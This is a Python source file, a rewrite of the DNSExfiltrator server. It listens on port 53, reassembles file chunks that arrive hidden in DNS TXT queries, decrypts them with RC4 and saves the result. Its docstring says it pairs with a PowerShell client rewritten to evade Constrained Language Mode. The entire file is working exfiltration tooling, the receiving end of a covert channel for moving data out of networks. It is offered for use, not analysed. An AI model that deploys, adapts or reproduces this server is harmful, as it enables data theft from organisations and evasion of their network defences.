#!/usr/bin/env -S python3 -u
"""
DNSExfiltrator Server - Python 3 rewrite of Arno0x/DNSExfiltrator/dnsexfiltrator.py

Same parameters as the original:
  python3 dnsexfiltrator.py -d <domain> -p <password>

No external dependencies (the original required dnslib).

Receives data exfiltrated via DNS TXT queries from either:
  - The original Arno0x client (C#, PowerShell, JScript)
  - Our CLM-safe Invoke-DNSExfiltrator.ps1 rewrite
"""

import argparse
import base64
import os
import socket
import struct
import sys
import time


# -- RC4 ------------------------------------------------------------------

class RC4:
    def __init__(self, key):
        self.state = list(range(256))
        self.x = 0
        self.y = 0
        key_bytes = key.encode() if isinstance(key, str) else key
        self._init(key_bytes)

    def _init(self, key):
        for i in range(256):
            self.x = (ord(chr(key[i % len(key)])) + self.state[i] + self.x) & 0xFF
            self.state[i], self.state[self.x] = self.state[self.x], self.state[i]
        self.x = 0

    def decrypt(self, data):
        output = bytearray()
        if isinstance(data, str):
            data = data.encode()
        for byte in data:
            self.x = (self.x + 1) & 0xFF
            self.y = (self.y + self.state[self.x]) & 0xFF
            self.state[self.x], self.state[self.y] = self.state[self.y], self.state[self.x]
            k = self.state[(self.state[self.x] + self.state[self.y]) & 0xFF]
            output.append(byte ^ k)
        return bytes(output)


# -- DNS helpers -----------------------------------------------------------

def parse_dns_query(data):
    """Return (transaction_id, qname_labels, qtype) from raw DNS packet."""
    if len(data) < 12:
        return None, None, None
    tid = data[:2]
    qdcount = struct.unpack("!H", data[4:6])[0]
    if qdcount < 1:
        return tid, None, None

    offset = 12
    labels = []
    while offset < len(data):
        length = data[offset]
        offset += 1
        if length == 0:
            break
        labels.append(data[offset:offset + length].decode(errors="replace"))
        offset += length

    qtype = struct.unpack("!H", data[offset:offset + 2])[0] if offset + 2 <= len(data) else 1
    return tid, labels, qtype


def build_txt_response(tid, raw_query, txt_value):
    """Build a DNS response with a TXT answer."""
    flags = 0x8180
    header = tid + struct.pack("!HHHHH", flags, 1, 1, 0, 0)
    question_start = 12
    qname_end = raw_query.index(b"\x00", question_start) + 1
    question_section = raw_query[question_start:qname_end + 4]

    txt_bytes = txt_value.encode() if isinstance(txt_value, str) else txt_value
    answer = b"\xc0\x0c"
    answer += struct.pack("!HH", 16, 1)         # TXT, IN
    answer += struct.pack("!I", 0)               # TTL
    txt_data = bytes([len(txt_bytes)]) + txt_bytes
    answer += struct.pack("!H", len(txt_data))
    answer += txt_data
    return header + question_section + answer


def build_nxdomain_response(tid, raw_query):
    """NXDOMAIN response — forces nslookup to retry without search suffix."""
    flags = 0x8183          # QR=1, AA=1, RCODE=3 (NXDOMAIN)
    header = tid + struct.pack("!HHHHH", flags, 1, 0, 0, 0)
    question_start = 12
    qname_end = raw_query.index(b"\x00", question_start) + 1
    question_section = raw_query[question_start:qname_end + 4]
    return header + question_section


# -- Base32 / Base64URL decode helpers -------------------------------------

def b32_decode(data):
    data = data.upper()
    padding = (8 - len(data) % 8) % 8
    return base64.b32decode(data + "=" * padding)


def b64url_decode(data):
    data = data.replace("-", "+").replace("_", "/")
    padding = (4 - len(data) % 4) % 4
    return base64.b64decode(data + "=" * padding)


def hex_decode(data):
    return bytes.fromhex(data)


# -- State -----------------------------------------------------------------

file_name = None
nb_chunks = 0
chunks = {}
encoding = None


def progress_bar(current, total, width=40):
    pct = current / total if total else 0
    filled = int(width * pct)
    bar = "#" * filled + "-" * (width - filled)
    sys.stdout.write(f"\r    [{bar}] {current}/{total} ({pct*100:.0f}%)")
    sys.stdout.flush()


# -- Main ------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(description="DNSExfiltrator Server (Python 3)")
    parser.add_argument("-d", "--domain", required=True,
                        help="Domain name to use for DNS requests")
    parser.add_argument("-p", "--password", required=True,
                        help="Password used to decrypt the exfiltrated data")
    args = parser.parse_args()

    domain = args.domain
    password = args.password

    global file_name, nb_chunks, chunks, encoding

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("", 53))

    print(f"[*] DNS server listening on port 53", flush=True)
    print(f"[*] Domain: {domain}", flush=True)
    print(f"[*] Password: {password}", flush=True)
    print(f"[*] Waiting for queries...\n", flush=True)

    sock.settimeout(30)

    try:
        while True:
            try:
                data, addr = sock.recvfrom(4096)
            except socket.timeout:
                if file_name is not None and len(chunks) > 0 and len(chunks) < nb_chunks:
                    missing = sorted(set(range(nb_chunks)) - set(chunks.keys()))
                    print(f"\n[!] Timeout: {len(chunks)}/{nb_chunks} chunks received, {len(missing)} missing", flush=True)
                    if len(missing) <= 20:
                        print(f"[!] Missing chunks: {missing}", flush=True)
                    print(f"[!] Assembling with what we have...", flush=True)
                    # fall through to assembly below
                    ordered = sorted(chunks.items())
                    full_data = "".join(v for _, v in ordered).replace(".", "")
                    try:
                        if encoding == "hex":
                            raw = hex_decode(full_data)
                        elif encoding == "base32":
                            raw = b32_decode(full_data)
                        else:
                            raw = b64url_decode(full_data)
                        rc4 = RC4(password)
                        decrypted = rc4.decrypt(raw)
                        out_name = f"{file_name}.zip"
                        with open(out_name, "wb") as f:
                            f.write(decrypted)
                        print(f"[+] File saved: {out_name} ({len(decrypted)} bytes) [PARTIAL - may be corrupt]\n", flush=True)
                    except Exception as e:
                        print(f"[-] Assembly failed: {e}", flush=True)
                    file_name = None
                    nb_chunks = 0
                    chunks = {}
                    encoding = None
                continue

            tid, labels, qtype = parse_dns_query(data)

            if labels is None:
                continue

            # Only handle TXT queries (type 16)
            if qtype != 16:
                try:
                    sock.sendto(build_nxdomain_response(tid, data), addr)
                except Exception:
                    pass
                continue

            qname = ".".join(labels)
            if not qname.lower().endswith(domain):
                try:
                    sock.sendto(build_nxdomain_response(tid, data), addr)
                except Exception:
                    pass
                continue

            # Strip domain suffix
            suffix_parts = domain.split(".")
            core = labels[:-len(suffix_parts)]

            if not core:
                sock.sendto(build_txt_response(tid, data, "ok"), addr)
                continue

            tag = core[0].lower()

            # ==============================================================
            # INIT - start of a new transfer
            # ==============================================================
            if tag == "init" and len(core) >= 2:
                init_data = ".".join(core[1:])
                decoded_str = None

                # Try hex first (CLM-safe client sends hex-encoded "filename|chunks")
                try:
                    decoded_str = hex_decode(init_data.replace(".", "")).decode(errors="replace")
                    encoding = "hex"
                except (ValueError, UnicodeDecodeError):
                    pass

                # Try base32 (original client)
                if decoded_str is None:
                    try:
                        decoded_str = b32_decode(init_data).decode(errors="replace")
                        encoding = "base32"
                    except Exception:
                        pass

                # Try base64url (original client, non-b32 mode)
                if decoded_str is None:
                    try:
                        decoded_str = b64url_decode(init_data.replace(".", "")).decode(errors="replace")
                        encoding = "base64"
                    except Exception:
                        pass

                if decoded_str and "|" in decoded_str:
                    parts = decoded_str.split("|")
                    file_name = parts[0]
                    nb_chunks = int(parts[1])
                    chunks = {}
                    if encoding == "hex":
                        print(f"[+] Data is hex-encoded (CLM-safe client)", flush=True)
                    elif encoding == "base32":
                        print(f"[+] Data is Base32-encoded", flush=True)
                    else:
                        print(f"[+] Data is Base64URL-encoded", flush=True)
                    print(f"[+] INIT received: file={file_name}, chunks={nb_chunks}", flush=True)
                else:
                    print(f"[-] INIT decode failed for: {init_data[:60]}", flush=True)

                sock.sendto(build_txt_response(tid, data, "OK"), addr)
                continue

            # ==============================================================
            # DATA CHUNKS - <chunkNum>.<encoded_data>.<domain>
            # ==============================================================
            if file_name is not None and len(core) >= 2:
                try:
                    chunk_num = int(core[0])
                    chunk_data = ".".join(core[1:])

                    chunks[chunk_num] = chunk_data
                    progress_bar(len(chunks), nb_chunks)

                    sock.sendto(build_txt_response(tid, data, str(chunk_num)), addr)

                    # All chunks received?
                    if len(chunks) >= nb_chunks and nb_chunks > 0:
                        print(f"\n[+] All {nb_chunks} chunks received")

                        # Reassemble
                        ordered = sorted(chunks.items())
                        full_data = "".join(v for _, v in ordered).replace(".", "")

                        # Decode
                        if encoding == "hex":
                            print("[+] Decoding hex...")
                            raw = hex_decode(full_data)
                        elif encoding == "base32":
                            print("[+] Decoding Base32...")
                            raw = b32_decode(full_data)
                        else:
                            print("[+] Decoding Base64URL...")
                            raw = b64url_decode(full_data)

                        # RC4 decrypt
                        print(f"[+] Decrypting using password [{password}]...")
                        rc4 = RC4(password)
                        decrypted = rc4.decrypt(raw)

                        # Write output
                        out_name = f"{file_name}.zip"
                        with open(out_name, "wb") as f:
                            f.write(decrypted)
                        print(f"[+] File saved: {out_name} ({len(decrypted)} bytes)\n")

                        # Reset
                        file_name = None
                        nb_chunks = 0
                        chunks = {}
                        encoding = None

                    continue
                except (ValueError, IndexError):
                    pass

            # Unknown query - reply anyway
            try:
                sock.sendto(build_txt_response(tid, data, "ok"), addr)
            except Exception:
                pass

    except KeyboardInterrupt:
        print("\n[*] Shutting down...")
    finally:
        sock.close()


if __name__ == "__main__":
    main()
